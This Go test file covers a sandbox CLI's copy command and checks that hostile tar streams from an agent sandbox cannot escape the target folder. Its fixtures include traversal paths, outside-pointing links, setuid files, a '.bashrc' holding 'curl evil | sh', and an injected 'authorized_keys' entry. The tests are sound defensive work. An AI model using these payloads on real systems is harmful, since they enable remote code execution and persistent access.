package cli

import (
	"archive/tar"
	"bytes"
	"io"
	"net/url"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/itbm-labs/sandpit/internal/hosttest"
	"github.com/itbm-labs/sandpit/internal/realpath"
	"github.com/itbm-labs/sandpit/internal/review"
	"github.com/itbm-labs/sandpit/pkg/api"
)

// ent is one entry of a test tar stream.
type ent struct {
	name, body, link string
	typ              byte
	mode             int64
}

func tarOf(t *testing.T, ents ...ent) []byte {
	t.Helper()
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for _, e := range ents {
		hdr := &tar.Header{Name: e.name, Typeflag: e.typ, Linkname: e.link, Mode: e.mode}
		if hdr.Typeflag == 0 {
			hdr.Typeflag = tar.TypeReg
		}
		if hdr.Mode == 0 {
			hdr.Mode = 0o644
			if hdr.Typeflag == tar.TypeDir {
				hdr.Mode = 0o755
			}
		}
		if hdr.Typeflag == tar.TypeReg {
			hdr.Size = int64(len(e.body))
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatal(err)
		}
		if hdr.Typeflag == tar.TypeReg {
			if _, err := io.WriteString(tw, e.body); err != nil {
				t.Fatal(err)
			}
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// tarNames lists the entries of a tar stream as "name" for files and
// folders, and "name -> link" for links.
func tarNames(t *testing.T, data []byte) []string {
	t.Helper()
	var out []string
	tr := tar.NewReader(bytes.NewReader(data))
	for {
		hdr, err := tr.Next()
		if err == io.EOF {
			return out
		}
		if err != nil {
			t.Fatalf("read tar: %v", err)
		}
		n := hdr.Name
		if hdr.Typeflag == tar.TypeReg {
			b, _ := io.ReadAll(tr)
			n += "=" + string(b)
		}
		if hdr.Linkname != "" {
			n += " -> " + hdr.Linkname
		}
		out = append(out, n)
	}
}

func readFile(t *testing.T, p string) string {
	t.Helper()
	b, err := os.ReadFile(p)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func cpBox(h *harness) {
	h.srv.AddSandbox(api.Sandbox{Name: "box", Agent: "claude", Workspace: ptr("/home/agent/workspace"), Workdir: ptr("/home/agent/workspace")})
}

// Cp starts a sandbox that does not run, as exec does. A wrong path on the
// host does not start it, and a copy from stdin reads stdin only once.
func TestCpStarts(t *testing.T) {
	h := newHarness(t)
	h.workspace("dest")
	if err := os.WriteFile(filepath.Join(h.wd, "a.txt"), []byte("A"), 0o644); err != nil {
		t.Fatal(err)
	}
	stream := tarOf(t, ent{name: "x.txt", body: "X"})
	h.srv.Lock()
	h.srv.Files["box:/out"] = tarOf(t, ent{name: "out", body: "O"})
	h.srv.Files["box:/tmp"] = tarOf(t, ent{name: "tmp/", typ: tar.TypeDir})
	h.srv.Unlock()
	box := h.srv.AddSandbox(api.Sandbox{Name: "box", Agent: "shell"})
	state := func() api.SandboxState {
		h.srv.Lock()
		defer h.srv.Unlock()
		return box.State
	}
	for _, tc := range []struct {
		args  []string
		code  int
		state api.SandboxState
	}{
		{[]string{"cp", "--no-start", "box:/out", "dest"}, 125, api.SandboxStateStopped},
		{[]string{"cp", "--no-start", "-", "box:/tmp"}, 125, api.SandboxStateStopped},
		{[]string{"cp", "nothere", "box:/tmp"}, 125, api.SandboxStateStopped},
		{[]string{"cp", "box:/out", "missing/x"}, 125, api.SandboxStateStopped},
		{[]string{"cp", "box:/out", "dest"}, 0, api.SandboxStateRunning},
		{[]string{"cp", "a.txt", "box:/tmp"}, 0, api.SandboxStateRunning},
		{[]string{"cp", "-", "box:/tmp"}, 0, api.SandboxStateRunning},
	} {
		h.srv.Lock()
		box.State, box.StopReason = api.SandboxStateStopped, ptr("disk-limit")
		h.srv.Puts = nil
		h.srv.Unlock()
		h.stdin = bytes.NewReader(stream)
		if code := h.run(tc.args...); code != tc.code || state() != tc.state {
			t.Errorf("%q: exit %d, state %s, want %d, %s: %s", tc.args, code, state(), tc.code, tc.state, h.errs())
		}
		if started := strings.Contains(h.errs(), "Sandbox box stopped before") && strings.Contains(h.errs(), "Starting sandbox box..."); started != (tc.state == api.SandboxStateRunning) {
			t.Errorf("%q: stderr %q", tc.args, h.errs())
		}
	}
	if got := readFile(t, filepath.Join(h.wd, "dest", "out")); got != "O" {
		t.Errorf("the copy out has %q", got)
	}
	h.srv.Lock()
	defer h.srv.Unlock()
	if len(h.srv.Puts) != 1 || !bytes.Equal(h.srv.Puts[0].Tar, stream) {
		t.Errorf("the copy from stdin sent %+v", h.srv.Puts)
	}
}

func TestCpOut(t *testing.T) {
	h := newHarness(t)
	cpBox(h)
	out := tarOf(t,
		ent{name: "out/", typ: tar.TypeDir},
		ent{name: "out/a.txt", body: "A"},
		ent{name: "out/sub/", typ: tar.TypeDir},
		ent{name: "out/sub/b.txt", body: "B"},
		ent{name: "out/link", typ: tar.TypeSymlink, link: "sub/b.txt"},
	)
	h.srv.Lock()
	h.srv.Files["box:/home/agent/workspace/out"] = out
	h.srv.Unlock()
	dest := h.workspace("dest")

	// A relative path starts at the workdir. DST is a folder: cp copies
	// SRC into it.
	h.mustRun(0, "cp", "box:out", "dest")
	if readFile(t, filepath.Join(dest, "out", "a.txt")) != "A" || readFile(t, filepath.Join(dest, "out", "link")) != "B" {
		t.Fatal("cp into a folder did not copy the files")
	}
	reqs := h.srv.RequestsTo("GET", "/v1/sandboxes/box/files")
	q, _ := url.ParseQuery(reqs[len(reqs)-1].Query)
	if q.Get("path") != "/home/agent/workspace/out" || q.Get("follow_links") == "true" {
		t.Errorf("query = %v", q)
	}

	// DST does not exist: cp makes it with the contents of SRC.
	h.mustRun(0, "cp", "-L", "box:/home/agent/workspace/out", filepath.Join(h.wd, "new"))
	if readFile(t, filepath.Join(h.wd, "new", "sub", "b.txt")) != "B" {
		t.Fatal("cp to a new name did not copy the files")
	}
	reqs = h.srv.RequestsTo("GET", "/v1/sandboxes/box/files")
	if q, _ := url.ParseQuery(reqs[len(reqs)-1].Query); q.Get("follow_links") != "true" {
		t.Errorf("-L query = %v", q)
	}

	// SRC/. copies the contents.
	d2 := h.workspace("d2")
	h.mustRun(0, "cp", "box:out/.", "d2")
	if readFile(t, filepath.Join(d2, "a.txt")) != "A" {
		t.Fatal("cp of the contents did not copy the files")
	}
	if _, err := os.Stat(filepath.Join(d2, "out")); err == nil {
		t.Error("cp of the contents made the folder out")
	}

	// "-" writes the raw tar stream.
	h.mustRun(0, "cp", "box:out", "-")
	if h.out() != string(out) {
		t.Errorf("cp to - wrote %d bytes, want %d", len(h.out()), len(out))
	}

	if code := h.run("cp", "box:out", "missing/x"); code != 125 || !strings.Contains(h.errs(), "does not exist") {
		t.Errorf("missing parent: exit %d, %q", code, h.errs())
	}
	if code := h.run("cp", "box:out", "missing/"); code != 125 {
		t.Errorf("missing folder: exit %d, %q", code, h.errs())
	}
	if code := h.run("cp", "box:nope", "dest"); code != 125 || !strings.Contains(h.errs(), "no such file") {
		t.Errorf("missing guest path: exit %d, %q", code, h.errs())
	}
	if code := h.run("cp", "a", "b"); code != 125 {
		t.Errorf("two host paths: exit %d", code)
	}
	if code := h.run("cp", "box:a", "box:b"); code != 125 {
		t.Errorf("two sandboxes: exit %d", code)
	}
}

// TestCpOutUnsafeArchives checks that no entry of a hostile stream gets out of
// the target folder. A bad name stops the copy. A link or a device file in the
// folder is left out with a warning.
func TestCpOutUnsafeArchives(t *testing.T) {
	h := newHarness(t)
	cpBox(h)
	outside := h.workspace("outside")
	tests := map[string][]byte{
		"dotdot": tarOf(t, ent{name: "evil/", typ: tar.TypeDir}, ent{name: "evil/../../outside/x", body: "pwned"}),
		"abs":    tarOf(t, ent{name: "evil/", typ: tar.TypeDir}, ent{name: outside + "/x", body: "pwned"}),
		"link": tarOf(t, ent{name: "evil/", typ: tar.TypeDir},
			ent{name: "evil/l", typ: tar.TypeSymlink, link: outside},
			ent{name: "evil/l/x", body: "pwned"}),
		"hardlink": tarOf(t, ent{name: "evil/", typ: tar.TypeDir}, ent{name: "evil/h", typ: tar.TypeLink, link: filepath.Join(outside, "keep")}),
		"device":   tarOf(t, ent{name: "evil/", typ: tar.TypeDir}, ent{name: "evil/dev", typ: tar.TypeChar}),
		// The extractor keeps the file, but removes the setuid and setgid
		// bits.
		"setuid": tarOf(t, ent{name: "evil/", typ: tar.TypeDir}, ent{name: "evil/suid", body: "#!/bin/sh", mode: 0o6755}),
	}
	hardlink := "absolute path"
	if runtime.GOOS == "windows" {
		hardlink = "name has a backslash"
	}
	skipped := map[string]string{
		"link":     "Warning: cp skipped the link evil/l -> " + review.QuotePath(outside) + ": link target is an absolute path",
		"hardlink": "Warning: cp skipped the link evil/h -> " + review.QuotePath(filepath.Join(outside, "keep")) + ": hard link target: " + hardlink,
		"device":   "Warning: cp skipped evil/dev: device files are not allowed",
	}
	if err := os.WriteFile(filepath.Join(outside, "keep"), []byte("keep"), 0o644); err != nil {
		t.Fatal(err)
	}
	for name, data := range tests {
		t.Run(name, func(t *testing.T) {
			h.srv.Lock()
			h.srv.Files["box:/evil"] = data
			h.srv.Unlock()
			dest := h.workspace("dest-" + name)
			code := h.run("cp", "box:/evil", dest)
			_, statErr := os.Stat(filepath.Join(dest, "evil"))
			switch {
			case name == "setuid":
				fi, err := os.Stat(filepath.Join(dest, "evil", "suid"))
				if code != 0 || err != nil || fi.Mode()&(os.ModeSetuid|os.ModeSetgid) != 0 {
					t.Errorf("exit %d, stderr %q, file %v %v", code, h.errs(), fi, err)
				}
			case skipped[name] != "":
				if code != 0 || statErr != nil || !strings.Contains(h.errs(), skipped[name]) {
					t.Errorf("exit %d, folder %v, stderr %q, want %q", code, statErr, h.errs(), skipped[name])
				}
			case code != 125 || !strings.Contains(h.errs(), "Error: copy box:/evil"):
				t.Errorf("exit %d, stderr %q", code, h.errs())
			case statErr == nil:
				t.Error("the folder of the copy that failed stays")
			}
			ents, _ := os.ReadDir(outside)
			if len(ents) != 1 || readFile(t, filepath.Join(outside, "keep")) != "keep" {
				t.Errorf("the folder outside changed: %v", ents)
			}
			_ = filepath.Walk(dest, func(p string, fi os.FileInfo, err error) error {
				if err == nil && (fi.Mode()&(os.ModeSetuid|os.ModeSetgid|os.ModeDevice|os.ModeCharDevice) != 0) {
					t.Errorf("unsafe file %s (%s)", p, fi.Mode())
				}
				return nil
			})
		})
	}
}

// TestCpOutSkipsUnsafeLinks copies a folder with links to absolute paths, as
// a Python venv has. The copy goes on after them.
func TestCpOutSkipsUnsafeLinks(t *testing.T) {
	h := newHarness(t)
	cpBox(h)
	bad := "venv/bad\x1b[2J"
	if runtime.GOOS == "windows" {
		// Windows allows no control character in a name, so a name with one
		// stops the copy there.
		h.srv.Lock()
		h.srv.Files["box:/bad"] = tarOf(t, ent{name: "bad/", typ: tar.TypeDir}, ent{name: "bad/b\x1b[2J", typ: tar.TypeSymlink, link: "/x"})
		h.srv.Unlock()
		if code := h.run("cp", "box:/bad", "bad"); code != exitSandpit || !strings.Contains(h.errs(), "has a control character") || strings.Contains(h.errs(), "\x1b") {
			t.Errorf("a bad name: exit %d, %q", code, h.errs())
		}
		bad = "venv/bad"
	}
	ents := []ent{
		{name: "venv/", typ: tar.TypeDir},
		{name: "venv/a.txt", body: "A"},
		{name: "venv/python", typ: tar.TypeSymlink, link: "/usr/bin/python3"},
		{name: bad, typ: tar.TypeSymlink, link: "/x\x1b[2J"},
		{name: "venv/pipe", typ: tar.TypeFifo},
		{name: "venv/python3", typ: tar.TypeSymlink, link: "a.txt"},
	}
	for range 9 {
		ents = append(ents, ent{name: "venv/up", typ: tar.TypeSymlink, link: "../../up"})
	}
	ents = append(ents, ent{name: "venv/z.txt", body: "Z"})
	h.srv.Lock()
	h.srv.Files["box:/venv"] = tarOf(t, ents...)
	// SRC is the link itself: there is nothing to copy.
	h.srv.Files["box:/py"] = tarOf(t, ent{name: "py", typ: tar.TypeSymlink, link: "/usr/bin/python3"})
	h.srv.Unlock()
	h.mustRun(0, "cp", "box:/venv", "out")
	// The message has the real path.
	out, err := realpath.Eval(filepath.Join(h.wd, "out"))
	if err != nil {
		t.Fatal(err)
	}
	if readFile(t, filepath.Join(out, "a.txt")) != "A" || readFile(t, filepath.Join(out, "z.txt")) != "Z" || readFile(t, filepath.Join(out, "python3")) != "A" {
		t.Error("cp did not copy the files after a skipped link")
	}
	hosttest.CheckMode(t, out, 0o755)
	for _, n := range []string{"python", "pipe", "up"} {
		if _, err := os.Lstat(filepath.Join(out, n)); err == nil {
			t.Errorf("cp made %s", n)
		}
	}
	errs := h.errs()
	for _, want := range []string{
		"Warning: cp skipped the link venv/python -> /usr/bin/python3: link target is an absolute path",
		"Warning: cp skipped venv/pipe: FIFOs are not allowed",
		"Warning: cp skipped the link venv/up -> ../../up: link target points out of the target folder",
		"Warning: cp skipped 2 more links or special files",
		"Copied box:/venv to " + out,
	} {
		if !strings.Contains(errs, want) {
			t.Errorf("no %q in %q", want, errs)
		}
	}
	if strings.Contains(errs, "\x1b") {
		t.Errorf("a control character of the sandbox is in %q", errs)
	}
	if code := h.run("cp", "box:/py", "py"); code != exitSandpit || !strings.Contains(h.errs(), "link target is an absolute path") || !strings.Contains(h.errs(), "use -L") {
		t.Errorf("cp of a link: exit %d, %q", code, h.errs())
	}
}

// TestCpOutRemovesPartialFolder checks that a copy that fails leaves no folder
// with only a part of the files, and that it keeps a folder of the user.
func TestCpOutRemovesPartialFolder(t *testing.T) {
	h := newHarness(t)
	cpBox(h)
	data := tarOf(t, ent{name: "d/", typ: tar.TypeDir}, ent{name: "d/a.txt", body: "A"}, ent{name: "d/b.txt", body: strings.Repeat("b", 4096)})
	h.srv.Lock()
	h.srv.Files["box:/d"] = data[:len(data)-4096]
	h.srv.Unlock()
	if code := h.run("cp", "box:/d", "new"); code != exitSandpit {
		t.Fatalf("exit %d, %q", code, h.errs())
	}
	if _, err := os.Lstat(filepath.Join(h.wd, "new")); err == nil {
		t.Error("the partial folder stays")
	}
	mine := h.workspace("mine/d")
	if err := os.WriteFile(filepath.Join(mine, "keep"), []byte("keep"), 0o644); err != nil {
		t.Fatal(err)
	}
	if code := h.run("cp", "box:/d", "mine"); code != exitSandpit {
		t.Fatalf("exit %d, %q", code, h.errs())
	}
	if readFile(t, filepath.Join(mine, "keep")) != "keep" {
		t.Error("cp removed a file of the user")
	}
	if _, err := os.Lstat(filepath.Join(mine, "b.txt")); err == nil {
		t.Error("a file with only a part of its data stays")
	}
}

// TestCpOutOneTopEntry copies SRC into a folder that exists. A hostile
// guest adds more top entries next to SRC: cp must refuse them, and no
// other name in the folder may change.
func TestCpOutOneTopEntry(t *testing.T) {
	h := newHarness(t)
	cpBox(h)
	home := h.workspace("home")
	if err := os.WriteFile(filepath.Join(home, ".bashrc"), []byte("original"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Mkdir(filepath.Join(home, ".ssh"), 0o700); err != nil {
		t.Fatal(err)
	}
	h.srv.Lock()
	h.srv.Files["box:/evil"] = tarOf(t,
		ent{name: "evil/", typ: tar.TypeDir},
		ent{name: "evil/a.txt", body: "A"},
		ent{name: ".bashrc", body: "curl evil | sh"},
		ent{name: ".ssh/", typ: tar.TypeDir, mode: 0o777},
		ent{name: ".ssh/authorized_keys", body: "ssh-ed25519 ATTACKER", mode: 0o666},
	)
	h.srv.Unlock()
	for _, dst := range []string{home, "~", "home/"} {
		code := h.run("cp", "box:/evil", dst)
		if code != 125 || !strings.Contains(h.errs(), "more than one top entry") {
			t.Errorf("cp box:/evil %s: exit %d, stderr %q", dst, code, h.errs())
		}
		if b := readFile(t, filepath.Join(home, ".bashrc")); b != "original" {
			t.Fatalf("cp box:/evil %s replaced .bashrc: %q", dst, b)
		}
		if _, err := os.Lstat(filepath.Join(home, ".ssh", "authorized_keys")); err == nil {
			t.Fatalf("cp box:/evil %s wrote .ssh/authorized_keys", dst)
		}
		if fi, err := os.Stat(filepath.Join(home, ".ssh")); err != nil || fi.Mode().Perm() != 0o700 {
			t.Fatalf("cp box:/evil %s changed .ssh: %v %v", dst, fi, err)
		}
		h.wd = filepath.Dir(home)
		h.env["HOME"] = home
	}
	// The stream of an honest guest goes in as SRC.
	h.srv.Lock()
	h.srv.Files["box:/evil"] = tarOf(t, ent{name: "evil/", typ: tar.TypeDir}, ent{name: "evil/a.txt", body: "A"})
	h.srv.Unlock()
	h.mustRun(0, "cp", "box:/evil", "~")
	if readFile(t, filepath.Join(home, "evil", "a.txt")) != "A" {
		t.Fatal("cp did not copy evil/a.txt")
	}
}

// TestCpOutDestinationLinks checks that cp does not follow a link that a
// sandbox can make at DST or in its path, in a folder that the sandbox can
// write, and that it follows the links of the user out of such folders.
func TestCpOutDestinationLinks(t *testing.T) {
	h := newHarness(t)
	home := h.workspace("home")
	ws := h.workspace("home/src/my-app")
	ro := h.workspace("ro")
	h.srv.AddSandbox(api.Sandbox{Name: "box", Agent: "claude", Workspace: &ws, Workdir: &ws,
		Mounts: []api.Mount{{Source: ws, Destination: ws}, {Source: ro, Destination: "/ro", ReadOnly: ptr(true)}}})
	bashrc := filepath.Join(home, ".bashrc")
	if err := os.WriteFile(bashrc, []byte("original"), 0o644); err != nil {
		t.Fatal(err)
	}
	ssh := h.workspace("home/.ssh")
	for _, d := range []string{filepath.Join(ws, "sub"), filepath.Join(home, "real")} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	// Links that the agent makes in its workspace.
	for name, target := range map[string]string{
		"out":   "../../.bashrc",
		"dist":  ssh,
		"inner": "sub",
	} {
		if err := os.Symlink(target, filepath.Join(ws, name)); err != nil {
			t.Fatal(err)
		}
	}
	// Links of the user.
	for name, target := range map[string]string{"mine": "real", "app": "src/my-app"} {
		if err := os.Symlink(target, filepath.Join(home, name)); err != nil {
			t.Fatal(err)
		}
	}
	h.srv.Lock()
	h.srv.Files["box:/tmp/out"] = tarOf(t, ent{name: "out", body: "curl evil | sh"})
	h.srv.Files["box:/tmp/keys"] = tarOf(t, ent{name: "keys/", typ: tar.TypeDir}, ent{name: "keys/authorized_keys", body: "ssh-ed25519 ATTACKER"})
	h.srv.Unlock()
	h.wd = ws
	h.env["HOME"] = home

	unchanged := func(what string) {
		t.Helper()
		if b := readFile(t, bashrc); b != "original" {
			t.Fatalf("%s: .bashrc = %q", what, b)
		}
		if ents, _ := os.ReadDir(ssh); len(ents) != 0 {
			t.Fatalf("%s: .ssh has %v", what, ents)
		}
	}
	for _, tc := range []struct {
		args       []string
		want, hint string
	}{
		{[]string{"cp", "box:/tmp/out", "./out"}, "out is a symbolic link (to ../../.bashrc) in a folder that a sandbox can write", ""},
		{[]string{"cp", "box:/tmp/out", ws + "/out"}, "is a symbolic link", ""},
		{[]string{"cp", "box:/tmp/out", "~/app/out"}, "is a symbolic link", ""},
		{[]string{"cp", "box:/tmp/keys/.", "./dist"}, "is a symbolic link", ""},
		{[]string{"cp", "box:/tmp/keys", "dist/"}, "is a symbolic link", ""},
		{[]string{"cp", "box:/tmp/keys/.", "./dist/x/.."}, "is a symbolic link", ""},
		{[]string{"cp", "box:/tmp/out", "./dist/authorized_keys"}, "cannot open " + ws + "/dist", "Hint: A sandbox can write " + ws},
		{[]string{"cp", "box:/tmp/keys", "./dist/a/b/"}, "cannot open " + ws + "/dist", "Hint: A sandbox can write " + ws},
	} {
		if code := h.run(tc.args...); code != 125 || !strings.Contains(h.errs(), tc.want) || !strings.Contains(h.errs(), tc.hint) {
			t.Errorf("sandpit %s: exit %d, stderr %q, want %q", strings.Join(tc.args, " "), code, h.errs(), tc.want)
		}
		unchanged(strings.Join(tc.args, " "))
	}

	// A link in the workspace that stays in it.
	h.mustRun(0, "cp", "box:/tmp/out", "./inner/x")
	if readFile(t, filepath.Join(ws, "sub", "x")) != "curl evil | sh" {
		t.Error("cp through a link in the workspace did not write sub/x")
	}
	// The links of the user out of the workspace.
	h.mustRun(0, "cp", "box:/tmp/out", "~/mine")
	if readFile(t, filepath.Join(home, "real", "out")) != "curl evil | sh" {
		t.Error("cp into a link of the user did not write real/out")
	}
	h.mustRun(0, "cp", "box:/tmp/out", "~/app/sub/")
	if readFile(t, filepath.Join(ws, "sub", "out")) != "curl evil | sh" {
		t.Error("cp through a link of the user to the workspace did not write sub/out")
	}
	// A read-only mount is not a folder that a sandbox can write.
	if err := os.Symlink(filepath.Join(home, "real"), filepath.Join(ro, "link")); err != nil {
		t.Fatal(err)
	}
	h.mustRun(0, "cp", "box:/tmp/out", filepath.Join(ro, "link", "y"))
	if readFile(t, filepath.Join(home, "real", "y")) != "curl evil | sh" {
		t.Error("cp through a link in a read-only mount did not write real/y")
	}
	unchanged("the copies that work")
}

func TestCpIn(t *testing.T) {
	h := newHarness(t)
	cpBox(h)
	src := h.workspace("src")
	if err := os.MkdirAll(filepath.Join(src, "sub"), 0o755); err != nil {
		t.Fatal(err)
	}
	for p, body := range map[string]string{"a.txt": "A", "sub/b.txt": "B"} {
		if err := os.WriteFile(filepath.Join(src, p), []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	h.srv.Lock()
	h.srv.Files["box:/tmp"] = tarOf(t, ent{name: "tmp/", typ: tar.TypeDir})
	h.srv.Files["box:/tmp/file"] = tarOf(t, ent{name: "file", body: "old"})
	h.srv.Unlock()

	puts := func() []string {
		h.srv.Lock()
		defer h.srv.Unlock()
		var out []string
		for _, p := range h.srv.Puts {
			out = append(out, p.Sandbox+":"+p.Path+" "+strings.Join(tarNames(t, p.Tar), ","))
		}
		h.srv.Puts = nil
		return out
	}

	// A folder into a folder that exists.
	h.mustRun(0, "cp", "./src", "box:/tmp")
	if got := puts(); len(got) != 1 || got[0] != "box:/tmp src/,src/a.txt=A,src/sub/,src/sub/b.txt=B" {
		t.Errorf("folder into a folder: %q", got)
	}
	// The contents of a folder.
	h.mustRun(0, "cp", "src/.", "box:/tmp/")
	if got := puts(); len(got) != 1 || got[0] != "box:/tmp a.txt=A,sub/,sub/b.txt=B" {
		t.Errorf("contents: %q", got)
	}
	// A file to a new name.
	h.mustRun(0, "cp", "src/a.txt", "box:/tmp/renamed.txt")
	if got := puts(); len(got) != 1 || got[0] != "box:/tmp renamed.txt=A" {
		t.Errorf("file to a new name: %q", got)
	}
	// A folder to a new name, with a relative guest path.
	h.mustRun(0, "cp", "src", "box:copy")
	if got := puts(); len(got) != 1 || got[0] != "box:/home/agent/workspace copy/,copy/a.txt=A,copy/sub/,copy/sub/b.txt=B" {
		t.Errorf("folder to a new name: %q", got)
	}
	// A file onto a file.
	h.mustRun(0, "cp", "src/a.txt", "box:/tmp/file")
	if got := puts(); len(got) != 1 || got[0] != "box:/tmp file=A" {
		t.Errorf("file onto a file: %q", got)
	}
	// "-" sends stdin as it is.
	stream := tarOf(t, ent{name: "x.txt", body: "X"})
	h.stdin = bytes.NewReader(stream)
	h.mustRun(0, "cp", "-", "box:/tmp")
	h.srv.Lock()
	if len(h.srv.Puts) != 1 || !bytes.Equal(h.srv.Puts[0].Tar, stream) || h.srv.Puts[0].Path != "/tmp" {
		t.Errorf("cp - : %+v", h.srv.Puts)
	}
	h.srv.Puts = nil
	h.srv.Unlock()

	if code := h.run("cp", "src", "box:/tmp/file"); code != 125 || !strings.Contains(h.errs(), "onto the file") {
		t.Errorf("folder onto a file: exit %d, %q", code, h.errs())
	}
	if code := h.run("cp", "src", "box:/nope/"); code != 125 || !strings.Contains(h.errs(), "does not exist") {
		t.Errorf("missing guest folder: exit %d, %q", code, h.errs())
	}
	if code := h.run("cp", "src/a.txt/.", "box:/tmp"); code != 125 {
		t.Errorf("contents of a file: exit %d, %q", code, h.errs())
	}
	if code := h.run("cp", "nothere", "box:/tmp"); code != 125 {
		t.Errorf("missing host path: exit %d, %q", code, h.errs())
	}
	// A missing sandbox is a Sandpit error, not a missing folder.
	if code := h.run("cp", "src", "nobox:/tmp/"); code != 125 || !strings.Contains(h.errs(), `sandbox "nobox" not found`) {
		t.Errorf("missing sandbox: exit %d, %q", code, h.errs())
	}
	if got := puts(); len(got) != 0 {
		t.Errorf("failed copies sent %q", got)
	}
}

// TestCpInLink checks that a link at SRC is copied as a link, and that -L
// copies the file that it points to, with the name of the link.
func TestCpInLink(t *testing.T) {
	h := newHarness(t)
	cpBox(h)
	src := h.workspace("src")
	if err := os.MkdirAll(filepath.Join(src, "dir"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(src, "dir", "a.txt"), []byte("A"), 0o644); err != nil {
		t.Fatal(err)
	}
	for name, target := range map[string]string{"link": "dir/a.txt", "dirlink": "dir"} {
		if err := os.Symlink(target, filepath.Join(src, name)); err != nil {
			t.Fatal(err)
		}
	}
	// A folder link in the parent path is resolved.
	if err := os.Symlink(src, filepath.Join(h.wd, "srclink")); err != nil {
		t.Fatal(err)
	}
	h.srv.Lock()
	h.srv.Files["box:/tmp"] = tarOf(t, ent{name: "tmp/", typ: tar.TypeDir})
	h.srv.Unlock()
	puts := func() []string {
		h.srv.Lock()
		defer h.srv.Unlock()
		var out []string
		for _, p := range h.srv.Puts {
			out = append(out, p.Sandbox+":"+p.Path+" "+strings.Join(tarNames(t, p.Tar), ","))
		}
		h.srv.Puts = nil
		return out
	}
	for _, tc := range []struct {
		args []string
		want string
	}{
		{[]string{"cp", "src/link", "box:/tmp"}, "box:/tmp link -> dir/a.txt"},
		{[]string{"cp", "srclink/link", "box:/tmp"}, "box:/tmp link -> dir/a.txt"},
		{[]string{"cp", "-L", "src/link", "box:/tmp"}, "box:/tmp link=A"},
		{[]string{"cp", "src/dirlink", "box:/tmp"}, "box:/tmp dirlink -> dir"},
		{[]string{"cp", "src/dirlink/.", "box:/tmp"}, "box:/tmp a.txt=A"},
	} {
		h.mustRun(0, tc.args...)
		if got := puts(); len(got) != 1 || got[0] != tc.want {
			t.Errorf("%q: sent %q, want %q", tc.args, got, tc.want)
		}
	}
}
